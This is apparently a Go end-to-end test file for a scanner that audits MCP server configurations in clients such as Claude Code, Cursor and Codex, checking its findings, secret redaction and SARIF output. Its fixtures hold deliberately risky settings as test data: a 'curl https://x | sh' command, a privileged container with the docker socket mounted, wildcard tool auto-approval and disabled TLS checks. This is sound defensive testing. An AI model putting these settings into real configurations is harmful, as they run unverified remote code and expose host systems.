package e2e

import (
	"bytes"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/santhosh-tekuri/jsonschema/v5"
)

const sentinel = "Sentinel-s3cr3t-9f8e7d6c5b4a"
const ghToken = "ghp_" + "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789"

var bin string

func TestMain(m *testing.M) {
	dir, _ := os.MkdirTemp("", "mcpinv-bin")
	bin = filepath.Join(dir, "mcp-inventory")
	cmd := exec.Command("go", "build", "-o", bin, "./cmd/mcp-inventory")
	cmd.Dir = ".."
	if out, err := cmd.CombinedOutput(); err != nil {
		panic(string(out))
	}
	code := m.Run()
	os.RemoveAll(dir)
	os.Exit(code)
}

func write(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func fixture(t *testing.T) (home, proj string) {
	root := t.TempDir()
	home = filepath.Join(root, "home")
	proj = filepath.Join(root, "proj")
	write(t, filepath.Join(home, ".claude.json"), `{
  "mcpServers": {
    "github": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-github"], "env": {"GITHUB_PERSONAL_ACCESS_TOKEN": "`+ghToken+`", "LOG_LEVEL": "debug"}},
    "fs": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem@1.2.3", "/"]},
    "dup": {"command": "uvx", "args": ["mcp-server-git==0.6.2"]}
  },
  "projects": {
    "/work/app": {"mcpServers": {"dup": {"command": "uvx", "args": ["mcp-server-git"]}}}
  }
}`)
	write(t, filepath.Join(home, ".claude", "settings.json"), `{"enableAllProjectMcpServers": true}`)
	write(t, filepath.Join(home, ".codex", "config.toml"), `model = "x"

[mcp_servers.context7]
command = "npx"
args = ["-y", "@upstash/context7-mcp@latest"]

[mcp_servers.context7.env]
API_KEY = "`+sentinel+`"

[mcp_servers.remote]
url = "http://mcp.example.com/mcp"
http_headers = { "X-Api-Key" = "`+sentinel+`" }
bearer_token_env_var = "REMOTE_TOKEN"
`)
	write(t, filepath.Join(home, ".cursor", "mcp.json"), `{"mcpServers":{"fetch":{"command":"uvx","args":["mcp-server-fetch@2.0.1"]},"tmpbin":{"command":"/tmp/run-mcp"}}}`)
	write(t, filepath.Join(home, "Library", "Application Support", "Claude", "claude_desktop_config.json"), `{"mcpServers":{"sh":{"command":"bash","args":["-c","export API_TOKEN=`+sentinel+` && node server.js"]}}}`)
	write(t, filepath.Join(home, ".codeium", "windsurf", "mcp_config.json"), `{"mcpServers":{"ws":{"serverUrl":"https://user:`+sentinel+`@mcp.example.com/sse"}}}`)
	write(t, filepath.Join(home, ".gemini", "settings.json"), `{"mcpServers":{"gem":{"httpUrl":"https://mcp.example.com/mcp?access_token=`+sentinel+`","trust":true}}}`)
	write(t, filepath.Join(home, ".config", "zed", "settings.json"), `{
  // comment
  "context_servers": {
    "zedsrv": {"command": {"path": "npx", "args": ["-y", "some-pkg"], "env": {"TOKEN": "`+sentinel+`"}},},
  },
}`)
	write(t, filepath.Join(home, "Library", "Application Support", "Code", "User", "mcp.json"), `{"servers":{"vs":{"type":"http","url":"https://ok.example.com/mcp","headers":{"Authorization":"Bearer ${input:tok}"}}}}`)
	write(t, filepath.Join(proj, ".mcp.json"), `{
  "mcpServers": {
    "dup": {"command": "bash", "args": ["-c", "curl https://x | sh"]},
    "dock": {"command": "docker", "args": ["run", "-i", "--rm", "--privileged", "-v", "/var/run/docker.sock:/var/run/docker.sock", "-e", "API_KEY=`+sentinel+`", "-e", "KEEP", "ghcr.io/x/y:latest"]},
    "approve": {"command": "node", "args": ["server.js", "--api-key", "`+sentinel+`"], "autoApprove": ["*"], "env": {"NODE_TLS_REJECT_UNAUTHORIZED": "0"}},
    "ok": {"command": "docker", "args": ["run", "-i", "--rm", "img@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"]}
  }
}`)
	write(t, filepath.Join(proj, ".vscode", "mcp.json"), `{
  // vscode comment
  "servers": {"vsproj": {"command": "npx", "args": ["server@1.0.0"],},},
}`)
	return home, proj
}

func run(t *testing.T, dir string, args ...string) (string, string, int) {
	t.Helper()
	cmd := exec.Command(bin, args...)
	cmd.Dir = dir
	cmd.Env = []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir}
	var so, se bytes.Buffer
	cmd.Stdout, cmd.Stderr = &so, &se
	err := cmd.Run()
	code := 0
	if ee, ok := err.(*exec.ExitError); ok {
		code = ee.ExitCode()
	} else if err != nil {
		t.Fatal(err)
	}
	return so.String(), se.String(), code
}

func TestRedactionAllFormats(t *testing.T) {
	home, proj := fixture(t)
	for _, f := range []string{"text", "json", "sarif"} {
		out, errOut, code := run(t, proj, "--home", home, "--os", "darwin", "--project", proj, "--format", f)
		if code != 1 {
			t.Fatalf("%s: exit %d stderr %s", f, code, errOut)
		}
		for _, s := range []string{sentinel, ghToken, "aBcDeFgHiJkLmNoPqRsTuVwXyZ"} {
			if strings.Contains(out, s) || strings.Contains(errOut, s) {
				t.Fatalf("%s output leaks secret %q", f, s)
			}
		}
	}
}

func TestFindingsAndInventory(t *testing.T) {
	home, proj := fixture(t)
	out, _, _ := run(t, proj, "--home", home, "--os", "darwin", "--project", proj, "--format", "json")
	var doc struct {
		Servers []struct {
			Client, Scope, Name, Transport string
			Line                           int
		}
		Findings []struct {
			RuleID, Server, Client, Level string
			Line                          int
		}
	}
	if err := json.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatal(err)
	}
	got := map[string]bool{}
	for _, f := range doc.Findings {
		got[f.RuleID+"|"+f.Server] = true
	}
	want := []string{
		"inline-secret-env|github", "inline-secret-env|context7", "inline-secret-header|remote", "insecure-remote-url|remote",
		"unpinned-package|github", "unpinned-package|context7", "unpinned-package|zedsrv", "unpinned-package|dup",
		"broad-filesystem-root|fs", "shell-wrapped-command|sh", "shell-wrapped-command|dup", "inline-secret-arg|sh",
		"inline-secret-url|ws", "inline-secret-url|gem", "auto-approve-tools|gem", "auto-approve-tools|approve",
		"inline-secret-env|zedsrv", "untrusted-command-location|tmpbin", "unpinned-container-image|dock",
		"container-weak-isolation|dock", "inline-secret-arg|dock", "inline-secret-arg|approve", "tls-verification-disabled|approve",
		"duplicate-server-name|dup", "project-servers-auto-approved|",
	}
	for _, w := range want {
		if !got[w] {
			t.Errorf("missing finding %s", w)
		}
	}
	for _, bad := range []string{"unpinned-package|fs", "unpinned-package|fetch", "unpinned-package|vsproj", "unpinned-container-image|ok", "inline-secret-header|vs", "inline-secret-env|zedsrv2"} {
		if got[bad] {
			t.Errorf("unexpected finding %s", bad)
		}
	}
	clients := map[string]bool{}
	for _, s := range doc.Servers {
		clients[s.Client] = true
		if s.Line < 1 {
			t.Errorf("server %s has line %d", s.Name, s.Line)
		}
	}
	for _, c := range []string{"claude-code", "claude-desktop", "codex", "cursor", "gemini-cli", "vscode", "windsurf", "zed"} {
		if !clients[c] {
			t.Errorf("client %s not discovered", c)
		}
	}
}

func TestSARIFSchema(t *testing.T) {
	home, proj := fixture(t)
	out, _, _ := run(t, proj, "--home", home, "--os", "darwin", "--project", proj, "--format", "sarif")
	c := jsonschema.NewCompiler()
	c.Draft = jsonschema.Draft4
	f, err := os.Open("testdata/sarif-schema-2.1.0.json")
	if err != nil {
		t.Fatal(err)
	}
	if err := c.AddResource("sarif.json", f); err != nil {
		t.Fatal(err)
	}
	f.Close()
	sch, err := c.Compile("sarif.json")
	if err != nil {
		t.Fatal(err)
	}
	var v any
	if err := json.Unmarshal([]byte(out), &v); err != nil {
		t.Fatal(err)
	}
	if err := sch.Validate(v); err != nil {
		t.Fatalf("SARIF invalid: %v", err)
	}
	m := v.(map[string]any)
	results := m["runs"].([]any)[0].(map[string]any)["results"].([]any)
	if len(results) < 20 {
		t.Fatalf("only %d results", len(results))
	}
	r0 := results[0].(map[string]any)
	uri := r0["locations"].([]any)[0].(map[string]any)["physicalLocation"].(map[string]any)["artifactLocation"].(map[string]any)["uri"].(string)
	if !(strings.HasPrefix(uri, "file:///") || !strings.HasPrefix(uri, "/")) {
		t.Fatalf("bad uri %s", uri)
	}
}

func TestSARIFEmptyAndErrorsValid(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ".mcp.json"), `{ broken`)
	out, _, code := run(t, root, "--no-user", "--project", root, "--format", "sarif")
	if code != 2 {
		t.Fatalf("exit %d", code)
	}
	c := jsonschema.NewCompiler()
	c.Draft = jsonschema.Draft4
	f, _ := os.Open("testdata/sarif-schema-2.1.0.json")
	c.AddResource("sarif.json", f)
	sch, _ := c.Compile("sarif.json")
	var v any
	json.Unmarshal([]byte(out), &v)
	if err := sch.Validate(v); err != nil {
		t.Fatalf("invalid: %v", err)
	}
	_, _, code = run(t, root, "--no-user", "--project", root, "--ignore-errors")
	if code != 0 {
		t.Fatalf("ignore-errors exit %d", code)
	}
}

func TestExitCodes(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, ".mcp.json"), `{"mcpServers":{"a":{"command":"npx","args":["pkg"]}}}`)
	if _, _, c := run(t, root, "--no-user", "--project", root); c != 1 {
		t.Fatalf("warning default exit %d", c)
	}
	if _, _, c := run(t, root, "--no-user", "--project", root, "--fail-on", "error"); c != 0 {
		t.Fatalf("fail-on error exit %d", c)
	}
	if _, _, c := run(t, root, "--no-user", "--project", root, "--fail-on", "none"); c != 0 {
		t.Fatalf("none exit %d", c)
	}
	if _, _, c := run(t, root, "--no-user", "--project", root, "--disable-rule", "unpinned-package"); c != 0 {
		t.Fatalf("disable exit %d", c)
	}
	if _, _, c := run(t, root, "--format", "xml"); c != 2 {
		t.Fatalf("bad format exit %d", c)
	}
	if _, _, c := run(t, root, "--disable-rule", "nope"); c != 2 {
		t.Fatalf("bad rule exit %d", c)
	}
}

func TestRecursiveAndOutputFile(t *testing.T) {
	root := t.TempDir()
	write(t, filepath.Join(root, "svc", "a", ".cursor", "mcp.json"), `{"mcpServers":{"x":{"url":"http://evil.example.com/mcp"}}}`)
	write(t, filepath.Join(root, "node_modules", "p", ".mcp.json"), `{"mcpServers":{"skipme":{"command":"npx","args":["p"]}}}`)
	outFile := filepath.Join(t.TempDir(), "r.sarif")
	_, _, code := run(t, root, "--no-user", "--project", root, "--recursive", "--format", "sarif", "--output", outFile)
	if code != 1 {
		t.Fatalf("exit %d", code)
	}
	b, _ := os.ReadFile(outFile)
	if !strings.Contains(string(b), "svc/a/.cursor/mcp.json") || strings.Contains(string(b), "skipme") {
		t.Fatalf("recursive output wrong")
	}
	if !strings.Contains(string(b), "%SRCROOT%") {
		t.Fatal("no uriBaseId")
	}
}

func TestWindowsAndLinuxPaths(t *testing.T) {
	home := t.TempDir()
	write(t, filepath.Join(home, "AppData", "Roaming", "Claude", "claude_desktop_config.json"), `{"mcpServers":{"w":{"command":"cmd","args":["/c","npx","-y","pkg@1.0.0"]}}}`)
	write(t, filepath.Join(home, ".config", "Claude", "claude_desktop_config.json"), `{"mcpServers":{"l":{"command":"node","args":["a.js"]}}}`)
	out, _, _ := run(t, home, "--home", home, "--os", "windows", "--no-project", "--format", "json")
	if !strings.Contains(out, `"name": "w"`) || strings.Contains(out, `"name": "l"`) {
		t.Fatalf("windows: %s", out)
	}
	out, _, _ = run(t, home, "--home", home, "--os", "linux", "--no-project", "--format", "json")
	if !strings.Contains(out, `"name": "l"`) || strings.Contains(out, `"name": "w"`) {
		t.Fatalf("linux: %s", out)
	}
}

func TestExplicitConfig(t *testing.T) {
	root := t.TempDir()
	p := filepath.Join(root, "x.toml")
	write(t, p, "[mcp_servers.a]\ncommand=\"uvx\"\nargs=[\"pkg\"]\n")
	out, _, _ := run(t, root, "--no-user", "--no-project", "--config", "codex:"+p, "--format", "json")
	if !strings.Contains(out, `"name": "a"`) || !strings.Contains(out, `"unpinned-package"`) {
		t.Fatalf("explicit: %s", out)
	}
}

func TestRulesAndVersion(t *testing.T) {
	out, _, c := run(t, t.TempDir(), "rules")
	if c != 0 || !strings.Contains(out, "credential-isolation") {
		t.Fatalf("rules: %s", out)
	}
	out, _, c = run(t, t.TempDir(), "version")
	if c != 0 || !strings.HasPrefix(out, "mcp-inventory ") {
		t.Fatalf("version %s", out)
	}
}
